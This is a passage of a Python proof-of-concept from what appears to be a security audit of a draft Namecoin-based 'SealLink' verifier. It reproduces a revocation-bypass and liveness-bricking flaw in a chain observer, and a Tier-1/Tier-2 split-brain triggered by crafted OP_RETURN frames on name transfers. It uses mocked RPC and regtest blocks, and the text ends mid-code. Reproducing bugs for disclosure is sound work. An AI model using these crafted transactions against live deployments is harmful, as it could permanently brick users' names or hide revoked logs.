#!/usr/bin/env python3
"""
PoC 05 (HIGH H-01 & H-02):
  - H-01: `ColdNamecoinObserver` Stale Handover-Terminal Head & Multi-Log `trusted_log_heads`
          Revocation Bypass (`nc_rpc_adapter.py:394, 1884-1893`).
  - H-02: Tier-1 / Tier-2 `SPEC-02 §3.3` Split-Brain on Ownership-Transfer `SLNK` Frames:
          Permanent Tier-2 Name Bricking (`TICKET_PROOF_INVALID` on malformed transfer `SLNK`)
          & Tier-1 Dropping Valid Co-Sent `0x0b` on `P1 -> P2` Cold Rotation
          (`seallink_verifier.py:2850-2858, 3081, 11105-11127`).

Exit 0 iff BOTH exploits AND controls reproduce against unmodified draft.19 (fe8cc226).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import nc_rpc_adapter as nca
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
GENESIS_REG = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_h01_cold_observer_trusted_log_heads_brick_and_global_skip() -> None:
    """
    Two `D19-FIX-04` defects in `ColdNamecoinObserver.build_chain_view` (`tools/nc_rpc_adapter.py`):
      1A (Liveness Brick on EVERY Valid >256-Block-Old Ticket Under `trusted_log_heads`):
         When a stateful Gatekeeper passes `trusted_log_heads=[cp3_tx]` to avoid re-walking past
         its cached head, `log_back_q:1839` stops at `cp3_tx` and never fetches intermediate `cp2_tx`.
         Meanwhile `_collect_wire_hints:364,399` STILL enqueues the ticket's historical inclusion
         checkpoint `(cp1_tx, 1)` (and `cp1.prev_log_outpoint`), forcing `_find_spender_cold(cp1_tx, 1)`
         to scan `[h_cp1 .. tip_h]`. Whenever `tip_h - h_cp1 > 256` (~42h), `SPENDER_SCAN_LIMIT_EXCEEDED`
         sets `utxo_rpc_failed=True` -> `node_reachable=False` (`CHAIN_UNHEALTHY`), permanently bricking
         every honest ArtifactTicket older than 256 blocks!
      1B (Global Multi-Log `log_genesis_outpoints` Suppression at `L1884`):
         Passing ANY unrelated `trusted_log_heads=[t_n1_head]` (Notary 1) globally skips ALL
         `log_genesis_outpoints` (`if not trusted_log_head_set:`), leaving Notary 2's
         `TrustedEpochAnchor` genesis seal unwalked and hiding `L3` successor spends (`t_term:1 -> t_l3_1`).
    """
    eco = bd11._build_log_ecosystem("h01-n2", role="notary", with_4_checkpoints=False)
    iss_sk = eco["iss_role"]["sk"]
    iss_name = eco["iss_name"]
    seal0_pol = eco["seal_pol"]
    seal0_spk = rm._spk_hex(seal0_pol)
    seal1_kp = rm._kp("h01-n2-l3-seal")
    seal1_pol = {"kind": "key", "pk": seal1_kp["comp"]}
    seal1_spk = rm._spk_hex(seal1_pol)
    iss_pol = eco["iss_pol"]
    iss_spk = bytes.fromhex(rm._spk_hex(iss_pol))

    # Build a 4-checkpoint regtest log: gen(h=250) -> cp1(seq=1, h=260) -> cp2(seq=2, h=350) -> cp3(seq=3, h=480) -> cp4(seq=4, h=600)
    # Note: 605 - 260 = 345 > max_spender_scan_blocks(256), while each step <= 130 < heartbeat_max_blocks(1008)!
    lid = sl.compute_log_id("regtest", GENESIS_REG, "notary", iss_name, eco["iss_reg"], eco["gen_op"])
    cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_REG, "genesis_seal_outpoint": eco["gen_op"],
        "issuer": {**eco["iss_role_pin"]}, "log_id": lid, "network": "regtest",
        "next_log_policy": seal0_pol, "next_log_vout": 1,
        "prev_log_outpoint": eco["gen_op"],
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp1_env = sl.sign_envelope(cp1_p, [iss_sk])
    cp1_sid = sl.checkpoint_state_id(cp1_p)
    t_cp1 = _h32("h01-cp1")

    cp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, cp1_sid).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_REG, "genesis_seal_outpoint": eco["gen_op"],
        "issuer": {**eco["iss_role_pin"]}, "log_id": lid, "network": "regtest",
        "next_log_policy": seal0_pol, "next_log_vout": 1,
        "prev_checkpoint_id": cp1_sid, "prev_log_outpoint": {"txid": t_cp1, "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp2_env = sl.sign_envelope(cp2_p, [iss_sk])
    cp2_sid = sl.checkpoint_state_id(cp2_p)
    t_cp2 = _h32("h01-cp2")

    cp3_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth([sl.ckpt_leaf(1, cp1_sid), sl.ckpt_leaf(2, cp2_sid)]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_REG, "genesis_seal_outpoint": eco["gen_op"],
        "issuer": {**eco["iss_role_pin"]}, "log_id": lid, "network": "regtest",
        "next_log_policy": seal0_pol, "next_log_vout": 1,
        "prev_checkpoint_id": cp2_sid, "prev_log_outpoint": {"txid": t_cp2, "vout": 1},
        "role": "notary", "seq": 3, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp3_env = sl.sign_envelope(cp3_p, [iss_sk])
    cp3_sid = sl.checkpoint_state_id(cp3_p)
    t_cp3 = _h32("h01-cp3")

    cp4_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth([sl.ckpt_leaf(1, cp1_sid), sl.ckpt_leaf(2, cp2_sid), sl.ckpt_leaf(3, cp3_sid)]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_REG, "genesis_seal_outpoint": eco["gen_op"],
        "issuer": {**eco["iss_role_pin"]}, "log_id": lid, "network": "regtest",
        "next_log_policy": seal0_pol, "next_log_vout": 1,
        "prev_checkpoint_id": cp3_sid, "prev_log_outpoint": {"txid": t_cp3, "vout": 1},
        "role": "notary", "seq": 4, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp4_env = sl.sign_envelope(cp4_p, [iss_sk])
    t_cp4 = _h32("h01-cp4")

    # Separate Notary 1 cached head + Notary 2 genesis seal spent by L3 for Part 1B
    t_n1_head = _h32("h01-n1-persisted-head")
    t_n2_gen = _h32("h01-n2-gen")
    t_n2_term = _h32("h01-n2-term")
    t_n2_l3 = _h32("h01-n2-l3")

    tip_h = 605
    blk_hashes = {h: _h32(f"h01-blk-{h}") for h in range(0, tip_h + 1)}
    blk_hashes[0] = GENESIS_REG
    iss_reg_tx = eco["iss_reg"]["txid"]
    iss_upd_tx = _h32("h01-iss-renew")
    iss_val = sl.jcs_encode({"link": {"notary": eco["iss_role"]["xonly"]}})
    iss_fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", iss_spk, name=iss_name.encode(), rand=b"\x11" * 20, value=iss_val).hex()
    iss_up_spk = sl.encode_name_output("NAME_UPDATE", iss_spk, name=iss_name.encode(), value=iss_val).hex()
    sig_dummy = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"
    # Add funding prevout tx for iss_reg_tx so NAME_FIRSTUPDATE has self-funded Profile-W prevout
    t_cb_iss = _h32("h01-cb-iss")
    t_cb0 = _h32("h01-cb0")
    txs_rpc = {
        t_cb_iss: {
            "txid": t_cb_iss, "blockhash": blk_hashes[230], "confirmations": tip_h - 230 + 1, "version": 2,
            "vin": [{"coinbase": "010203"}],
            "vout": [{"n": 0, "value": 0.0002, "scriptPubKey": {"hex": iss_spk.hex()}}],
        },
        t_cb0: {
            "txid": t_cb0, "blockhash": blk_hashes[230], "confirmations": tip_h - 230 + 1, "version": 2,
            "vin": [{"coinbase": "040506"}],
            "vout": [{"n": 0, "value": 0.0002, "scriptPubKey": {"hex": iss_spk.hex()}}],
        },
        iss_reg_tx: {
            "txid": iss_reg_tx, "blockhash": blk_hashes[240], "confirmations": tip_h - 240 + 1, "version": 2,
            "vin": [{"txid": t_cb_iss, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, eco["iss_own"]["comp"]]}],
            "vout": [{"n": 0, "value": 0.0001, "scriptPubKey": {"hex": iss_fu_spk}}],
        },
        iss_upd_tx: {
            "txid": iss_upd_tx, "blockhash": blk_hashes[595], "confirmations": tip_h - 595 + 1, "version": 2,
            "vin": [{"txid": iss_reg_tx, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, eco["iss_own"]["comp"]]}],
            "vout": [{"n": 0, "value": 0.0001, "scriptPubKey": {"hex": iss_up_spk}}],
        },
        eco["gen_op"]["txid"]: {
            "txid": eco["gen_op"]["txid"], "blockhash": blk_hashes[250], "confirmations": tip_h - 250 + 1, "version": 2,
            "vin": [{"txid": t_cb0, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, eco["iss_own"]["comp"]]}],
            "vout": [{"n": 0, "value": 0.0001, "scriptPubKey": {"hex": seal0_spk}}],
        },
        t_cp1: {
            "txid": t_cp1, "blockhash": blk_hashes[260], "confirmations": tip_h - 260 + 1, "version": 2,
            "vin": [{"txid": eco["gen_op"]["txid"], "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, seal0_pol["pk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex()}},
                {"n": 1, "value": 0.0001, "scriptPubKey": {"hex": seal0_spk}},
            ],
        },
        t_cp2: {
            "txid": t_cp2, "blockhash": blk_hashes[520], "confirmations": tip_h - 520 + 1, "version": 2,
            "vin": [{"txid": t_cp1, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, seal0_pol["pk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex()}},
                {"n": 1, "value": 0.0001, "scriptPubKey": {"hex": seal0_spk}},
            ],
        },
        t_cp3: {
            "txid": t_cp3, "blockhash": blk_hashes[560], "confirmations": tip_h - 560 + 1, "version": 2,
            "vin": [{"txid": t_cp2, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, seal0_pol["pk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, sl.content_addr(cp3_env)).hex()}},
                {"n": 1, "value": 0.0001, "scriptPubKey": {"hex": seal0_spk}},
            ],
        },
        t_cp4: {
            "txid": t_cp4, "blockhash": blk_hashes[600], "confirmations": tip_h - 600 + 1, "version": 2,
            "vin": [{"txid": t_cp3, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, seal0_pol["pk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, sl.content_addr(cp4_env)).hex()}},
                {"n": 1, "value": 0.0001, "scriptPubKey": {"hex": seal0_spk}},
            ],
        },
        t_n1_head: {
            "txid": t_n1_head, "blockhash": blk_hashes[590], "confirmations": tip_h - 590 + 1, "version": 2,
            "vin": [{"txid": _h32("h01-n1-prev"), "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, seal0_pol["pk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, _h32("h01-n1-ca")).hex()}},
                {"n": 1, "value": 0.0001, "scriptPubKey": {"hex": seal0_spk}},
            ],
        },
        t_n2_gen: {
            "txid": t_n2_gen, "blockhash": blk_hashes[550], "confirmations": tip_h - 550 + 1, "version": 2,
            "vin": [{"txid": _h32("h01-cb-n2"), "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, eco["iss_own"]["comp"]]}],
            "vout": [{"n": 0, "value": 0.0001, "scriptPubKey": {"hex": seal0_spk}}],
        },
        t_n2_term: {
            "txid": t_n2_term, "blockhash": blk_hashes[560], "confirmations": tip_h - 560 + 1, "version": 2,
            "vin": [{"txid": t_n2_gen, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, seal0_pol["pk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, _h32("h01-n2-term-ca")).hex()}},
                {"n": 1, "value": 0.0001, "scriptPubKey": {"hex": seal1_spk}},
            ],
        },
        t_n2_l3: {
            "txid": t_n2_l3, "blockhash": blk_hashes[570], "confirmations": tip_h - 570 + 1, "version": 2,
            "vin": [{"txid": t_n2_term, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [sig_dummy, seal1_pol["pk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, _h32("h01-n2-l3-ca")).hex()}},
                {"n": 1, "value": 0.0001, "scriptPubKey": {"hex": seal1_spk}},
            ],
        },
    }
    unspent = {
        (t_cp4, 1): {"confirmations": tip_h - 600 + 1, "scriptPubKey": {"hex": seal0_spk}},
        (t_n1_head, 1): {"confirmations": tip_h - 590 + 1, "scriptPubKey": {"hex": seal0_spk}},
        (t_n2_l3, 1): {"confirmations": tip_h - 570 + 1, "scriptPubKey": {"hex": seal1_spk}},
        (iss_upd_tx, 0): {"confirmations": tip_h - 595 + 1, "scriptPubKey": {"hex": iss_up_spk}},
    }

    def rpc(method: str, *params):
        if method == "getblockchaininfo":
            return {"blocks": tip_h, "bestblockhash": blk_hashes[tip_h], "chain": "regtest", "headers": tip_h, "initialblockdownload": False, "mediantime": 1795220000}
        if method == "getindexinfo":
            return {"txindex": {"synced": True}}
        if method == "getblockhash":
            return blk_hashes[int(params[0])]
        if method == "getblockheader":
            bh = params[0]
            h = next(k for k, val in blk_hashes.items() if val == bh)
            return {"hash": bh, "height": h, "time": 1795220000 - (tip_h - h) * 600, "mediantime": 1795220000 - (tip_h - h) * 600, "confirmations": tip_h - h + 1}
        if method == "getblock":
            bh = params[0]
            h = next(k for k, val in blk_hashes.items() if val == bh)
            b_txs = [tx for tx in txs_rpc.values() if tx["blockhash"] == bh]
            return {"hash": bh, "height": h, "tx": b_txs, "time": 1795220000 - (tip_h - h) * 600, "mediantime": 1795220000 - (tip_h - h) * 600}
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            txid = params[0]
            if txid in txs_rpc:
                return txs_rpc[txid]
            raise RuntimeError("error code: -5 No such mempool or blockchain transaction")
        if method == "gettxout":
            return unspent.get((params[0], int(params[1])))
        if method == "name_history":
            if params[0] == iss_name:
                return [
                    {"name": iss_name, "value": iss_val.decode(), "txid": iss_reg_tx, "vout": 0, "height": 240, "ismine": False},
                    {"name": iss_name, "value": iss_val.decode(), "txid": iss_upd_tx, "vout": 0, "height": 595, "ismine": False},
                ]
            raise RuntimeError("error code: -4 name not found")
        raise RuntimeError(f"unexpected RPC: {method}")

    v_reg = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=GENESIS_REG, enabled_modules=sv.ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)

    # --- 1A: Honest ArtifactTicket carrying inclusion cp1(h=260) + head cp4(h=600) ---
    ticket_wire = {
        "checkpoint": cp1_env, "checkpoint_txid": t_cp1,
        "head_checkpoint": cp4_env, "head_checkpoint_txid": t_cp4,
    }
    # Control (cold start, no trusted_log_heads): log_back_q walks cp4->cp3->cp2->cp1 -> node_reachable=True & ADMIT!
    obs_1a_ctrl = nca.ColdNamecoinObserver(rpc, [("p1", rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_1a_ctrl = obs_1a_ctrl.build_chain_view(wire_objects=[ticket_wire])
    r_1a_ctrl = v_reg.verify_log_checkpoint(cp4_env, t_cp4, sv.ChainView(cv_1a_ctrl), is_head=True)

    # EXPLOIT 1A (production Gatekeeper passing its cached prior head trusted_log_heads=[t_cp3] as cp4 arrives):
    # log_back_q stops at t_cp3 (never fetches cp2 at h=520), queue calls _find_spender_cold(cp1, 1) across 260 > 256 blocks
    # -> SPENDER_SCAN_LIMIT_EXCEEDED -> node_reachable=False -> CHAIN_UNHEALTHY brick!
    obs_1a_exp = nca.ColdNamecoinObserver(rpc, [("p1", rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_1a_exp = obs_1a_exp.build_chain_view(wire_objects=[ticket_wire], trusted_log_heads=[t_cp3])
    r_1a_exp = v_reg.verify_log_checkpoint(cp4_env, t_cp4, sv.ChainView(cv_1a_exp), is_head=True)

    # --- 1B: Multi-log global log_genesis_outpoints suppression (`L1884`) ---
    anchor_n2_wire = {"genesis_seal_outpoint": {"txid": t_n2_gen, "vout": 0}, "checkpoint_txid": t_n2_term}
    obs_1b_ctrl = nca.ColdNamecoinObserver(rpc, [("p1", rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_1b_ctrl = obs_1b_ctrl.build_chain_view(wire_objects=[anchor_n2_wire])
    ctrl_1b_spent = cv_1b_ctrl["txs"][t_n2_term]["outputs"]["1"].get("spent_by_txid")

    obs_1b_exp = nca.ColdNamecoinObserver(rpc, [("p1", rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_1b_exp = obs_1b_exp.build_chain_view(wire_objects=[anchor_n2_wire], trusted_log_heads=[t_n1_head])
    exp_1b_spent = cv_1b_exp["txs"][t_n2_term]["outputs"]["1"].get("spent_by_txid")
    exp_1b_absent = cv_1b_exp["txs"][t_n2_term]["outputs"]["1"].get("absent_from_utxo", False)

    print("[H-01 - ColdNamecoinObserver `trusted_log_heads` >256-Block Ticket Brick & Multi-Log Genesis Suppression]")
    print(f"  1A Control (cold start, no trusted_log_heads):   node_reachable={cv_1a_ctrl['node_reachable']}, cp4={r_1a_ctrl.verdict}")
    print(f"  1A EXPLOIT (trusted_log_heads=[t_cp3]):          node_reachable={cv_1a_exp['node_reachable']}, cp4={r_1a_exp.verdict}/{r_1a_exp.refusal_code} (ALL >256-BLK TICKETS BRICKED!)")
    print(f"  1B Control (no Notary 1 trusted_log_head):       t_n2_term:1 spent_by={ctrl_1b_spent == t_n2_l3} (L3 discovered!)")
    print(f"  1B EXPLOIT (Notary 1 trusted_log_heads=[t_n1]):  node_reachable={cv_1b_exp['node_reachable']}, t_n2_term:1 spent_by={exp_1b_spent}, absent={exp_1b_absent} (L3 HIDDEN!)")

    assert cv_1a_ctrl["node_reachable"] is True and r_1a_ctrl.verdict == "ADMIT"
    assert cv_1a_exp["node_reachable"] is False and r_1a_exp.verdict == "REFUSE" and r_1a_exp.refusal_code == "CHAIN_UNHEALTHY"
    assert ctrl_1b_spent == t_n2_l3
    assert cv_1b_exp["node_reachable"] is True and exp_1b_spent is None and exp_1b_absent is False


def attack_h02_tier1_vs_tier2_ownership_transfer_slnk_splitbrain() -> None:
    """
    SPEC-02 §3.3 item 3 mandates ALL values & SLNK frames on ownership transfers (`owner_rotated=True`)
    are completely inert and MUST NEVER brick a name.
    - Tier-2 (`seallink_verifier.py:11105`) uses `slnk_authorized = spv_res["prev_owner_sighash_all"]`!
    - Part 2A: Seller attaches malformed SLNK `OP_RETURN` (reserved 0x06) to SIGHASH_ALL transfer P1 -> P2.
      Tier-1 ignores it cleanly (ADMIT), while EVERY Tier-2 SPV verifier PERMANENTLY bricks P2's name
      (`REFUSE/TICKET_PROOF_INVALID`)!
    - Part 2B: Owner attaches valid 0x0b(log_seal) to SIGHASH_ALL cold rotation P1 -> P2.
      Tier-2 records `slnk_frame = 0x0b` (with `owner_authored=False`), while Tier-1 SILENTLY DROPS it!
    """
    import struct

    def _varint(n: int) -> bytes:
        if n < 0xFD:
            return bytes([n])
        if n <= 0xFFFF:
            return b"\xfd" + struct.pack("<H", n)
        return b"\xfe" + struct.pack("<I", n)

    def _raw_tx(ver: int, ins: list[tuple[bytes, int, list[bytes]]], outs: list[tuple[int, bytes]]) -> bytes:
        has_wit = any(bool(w) for _, _, w in ins)
        b = bytearray(struct.pack("<I", ver))
        if has_wit:
            b.extend(b"\x00\x01")
        b.extend(_varint(len(ins)))
        for p_le, pv, _ in ins:
            b.extend(p_le + struct.pack("<I", pv) + b"\x00" + struct.pack("<I", 0xFFFFFFFF))
        b.extend(_varint(len(outs)))
        for sat, spk in outs:
            b.extend(struct.pack("<Q", sat) + _varint(len(spk)) + spk)
        if has_wit:
            for _, _, w in ins:
                b.extend(_varint(len(w)))
                for it in w:
                    b.extend(_varint(len(it)) + it)
        b.extend(struct.pack("<I", 0))
        return bytes(b)

    def _ecdsa_der(z32: bytes, sk_b: bytes) -> bytes:
        d_i = int.from_bytes(sk_b, "big")
        k_i = int.from_bytes(sl.sha256(b"h02-ecdsa:" + sk_b + z32), "big") % (sl._N - 1) + 1
        rp_i = sl._point_mul(sl._G, k_i)
        assert rp_i is not None
        rv = rp_i[0] % sl._N
        sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
        if sv_i > sl._N // 2:
            sv_i = sl._N - sv_i
        def _du(x: int) -> bytes:
            b = x.to_bytes((x.bit_length() + 7) // 8 or 1, "big")
            b = (b"\x00" + b) if (b[0] & 0x80) else b
            return b"\x02" + bytes([len(b)]) + b
        bd_i = _du(rv) + _du(sv_i)
        return b"\x30" + bytes([len(bd_i)]) + bd_i + b"\x01"

    def _mine_hdr(prev_hdr: bytes | None, mr_le: bytes, ntime: int) -> bytes:
        prev_le = sl.dsha256(prev_hdr) if prev_hdr is not None else (b"\x00" * 32)
        tgt = sl.bits_to_target(0x207FFFFF)
        nonce = 0
        while True:
            hdr = struct.pack("<I32s32sIII", 0x00010004, prev_le, mr_le, ntime, 0x207FFFFF, nonce)
            if int.from_bytes(sl.dsha256(hdr)[::-1], "big") <= tgt:
                return hdr
            nonce += 1

    def _blk_spv(prev_hdr_b: bytes, h_i: int, ntime_i: int, prev_raw: bytes, tx_raw: bytes) -> tuple[bytes, dict]:
        tx_t = sl.parse_raw_tx(tx_raw)
        w_res = b"\x00" * 32
        w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + tx_t["wtxid_le"]) + w_res)
        cb_raw = (
            struct.pack("<I", 1) + b"\x00\x01\x01" + (b"\x00" * 32) + struct.pack("<I", 0xFFFFFFFF)
            + b"\x02\x01" + bytes([h_i]) + struct.pack("<I", 0xFFFFFFFF) + b"\x01" + struct.pack("<Q", 5000)
            + _varint(38) + (b"\x6a\x24\xaa\x21\xa9\xed" + w_comm) + b"\x01\x20" + w_res + struct.pack("<I", 0)
        )
        cb_t = sl.parse_raw_tx(cb_raw)
        mr_le = sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"])
        hb = _mine_hdr(prev_hdr_b, mr_le, ntime_i)
        return hb, {
            "block_hash": sl.dsha256(hb)[::-1].hex(),
            "block_header_hex": hb.hex(),
            "block_height": h_i,
            "coinbase_merkle_branch": [tx_t["txid"]],
            "coinbase_tx_hex": cb_raw.hex(),
            "prevout_tx_hex": prev_raw.hex(),
            "tx_hex": tx_raw.hex(),
            "tx_index": 1,
            "txid_branch": [cb_t["txid"]],
            "wtxid_branch": ["00" * 32],
            "wtxid_coinbase_branch": [tx_t["wtxid"]],
        }

    # Canonical Namecoin regtest genesis header (matching GENESIS_REG)
    gen_hdr = struct.pack(
        "<I32s32sIII",
        1,
        b"\x00" * 32,
        bytes.fromhex("4a5e1e4baab89f3a32518a88c31bc87f618f76673e2cc77ab2127b7afdeda33b")[::-1],
        1296688602,
        0x207FFFFF,
        2,
    )
    gen_hash = sl.dsha256(gen_hdr)[::-1].hex()
    assert gen_hash == GENESIS_REG
    v_reg = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=gen_hash, enabled_modules=sv.ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)

    p1_kp = rm._kp("h02-seller-p1")
    p2_kp = rm._kp("h02-buyer-p2")
    p1_pol = {"kind": "key", "pk": p1_kp["comp"]}
    p2_pol = {"kind": "key", "pk": p2_kp["comp"]}
    p1_spk, _ = sl.compile_script_policy(p1_pol)
    p2_spk, _ = sl.compile_script_policy(p2_pol)
    p1_sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(p1_kp["comp"])) + b"\x88\xac"
    p2_sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(p2_kp["comp"])) + b"\x88\xac"
    name = "id/h02-transfer"
    name_b = name.encode("utf-8")
    rand_b = b"\x22" * 20
    now_t = 1296688660

    # Pre-build NAME_NEW + NAME_FIRSTUPDATE (h=1)
    nn_spk = sl.encode_name_output("NAME_NEW", p1_spk, hash20=sl.hash160(rand_b + name_b))
    nn_raw = _raw_tx(0x7100, [(b"\x44" * 32, 0, [])], [(1000, nn_spk)])
    nn_t = sl.parse_raw_tx(nn_raw)
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", p1_spk, name=name_b, rand=rand_b, value=b"{}")
    fu_u = sl.parse_raw_tx(_raw_tx(0x7100, [(nn_t["txid_le"], 0, [])], [(1000, fu_spk)]))
    fu_z = sl.compute_bip143_sighash(fu_u, 0, p1_sc, 1000, 0x01)
    fu_raw = _raw_tx(0x7100, [(nn_t["txid_le"], 0, [_ecdsa_der(fu_z, p1_kp["sk"]), bytes.fromhex(p1_kp["comp"])])], [(1000, fu_spk)])
    fu_t = sl.parse_raw_tx(fu_raw)
    h1_hdr, u0 = _blk_spv(gen_hdr, 1, 1296688610, nn_raw, fu_raw)
    reg_op = {"txid": fu_t["txid"], "vout": 0}

    def _build_3step_tier2(transfer_opreturns: list[bytes]):
        # Block 2: SIGHASH_ALL transfer P1 -> P2 (+ optional OP_RETURN outputs)
        t_spk = sl.encode_name_output("NAME_UPDATE", p2_spk, name=name_b, value=b"{}")
        t_outs = [(1000, t_spk)] + [(0, op_b) for op_b in transfer_opreturns]
        t_u = sl.parse_raw_tx(_raw_tx(0x7100, [(fu_t["txid_le"], 0, [])], t_outs))
        t_z = sl.compute_bip143_sighash(t_u, 0, p1_sc, 1000, 0x01)
        t_raw = _raw_tx(0x7100, [(fu_t["txid_le"], 0, [_ecdsa_der(t_z, p1_kp["sk"]), bytes.fromhex(p1_kp["comp"])])], t_outs)
        t_t = sl.parse_raw_tx(t_raw)
        h2_hdr, u1 = _blk_spv(h1_hdr, 2, 1296688620, fu_raw, t_raw)

        # Block 3: Honest self-update by buyer P2
        s_spk = sl.encode_name_output("NAME_UPDATE", p2_spk, name=name_b, value=b"{}")
        s_u = sl.parse_raw_tx(_raw_tx(0x7100, [(t_t["txid_le"], 0, [])], [(1000, s_spk)]))
        s_z = sl.compute_bip143_sighash(s_u, 0, p2_sc, 1000, 0x01)
        s_raw = _raw_tx(0x7100, [(t_t["txid_le"], 0, [_ecdsa_der(s_z, p2_kp["sk"]), bytes.fromhex(p2_kp["comp"])])], [(1000, s_spk)])
        h3_hdr, u2 = _blk_spv(h2_hdr, 3, 1296688630, t_raw, s_raw)

        page = {
            "genesis": gen_hash, "has_more": False,
            "headers": [
                {"header_hex": gen_hdr.hex(), "height": 0},
                {"header_hex": h1_hdr.hex(), "height": 1},
                {"header_hex": h2_hdr.hex(), "height": 2},
                {"header_hex": h3_hdr.hex(), "height": 3},
            ],
            "limit": 10, "name": name, "network": "regtest",
            "registration": reg_op, "type": "seallink-tier2-name-history/1",
            "updates": [u0, u1, u2],
        }
        return page, [u0, u1, u2]

    # Control: clean transfer (no SLNK on transfer) ADMITS in Tier-2!
    page_ctrl, _ = _build_3step_tier2([])
    r_t2_ctrl = v_reg.verify_tier2_name_history_page(page_ctrl, p2_pol, current_time=now_t)
    assert r_t2_ctrl.verdict == "ADMIT", f"Control failed: {r_t2_ctrl}"

    # EXPLOIT 2A: Malformed SLNK frame (reserved action 0x06) attached to SIGHASH_ALL transfer P1 -> P2!
    _tmp_slnk = bytearray(sl.encode_opreturn(0x0B, "00" * 32, h_c=1))
    _tmp_slnk[6] = 0x06
    bad_slnk = bytes(_tmp_slnk)
    page_brick, upds_brick = _build_3step_tier2([bad_slnk])
    r_t2_brick = v_reg.verify_tier2_name_history_page(page_brick, p2_pol, current_time=now_t)

    # Compare against Tier-1 on the IDENTICAL history!
    tx0 = sl.parse_raw_tx(bytes.fromhex(upds_brick[0]["tx_hex"]))
    tx1 = sl.parse_raw_tx(bytes.fromhex(upds_brick[1]["tx_hex"]))
    tx2 = sl.parse_raw_tx(bytes.fromhex(upds_brick[2]["tx_hex"]))
    ch_t1 = {
        "best_header_height": 5, "blocks": {upds_brick[0]["block_hash"]: 1, upds_brick[1]["block_hash"]: 2, upds_brick[2]["block_hash"]: 3, _h32("h02-tip"): 5},
        "clock_source": "regtest_deterministic", "clock_watermark": now_t - 10,
        "comparison_peers": [{"hash_at_tip": _h32("h02-tip"), "healthy": True, "height": 5, "id": "p1"}],
        "genesis": gen_hash, "in_ibd": False, "network": "regtest", "node_reachable": True, "now": now_t,
        "observation_bracket": {"consistent": True, "end": {"hash": _h32("h02-tip"), "height": 5}, "start": {"hash": _h32("h02-tip"), "height": 5}},
        "tip_first_sight": now_t, "tip_hash": _h32("h02-tip"), "tip_header_time": now_t, "tip_height": 5, "tip_median_time_past": now_t, "txindex": True,
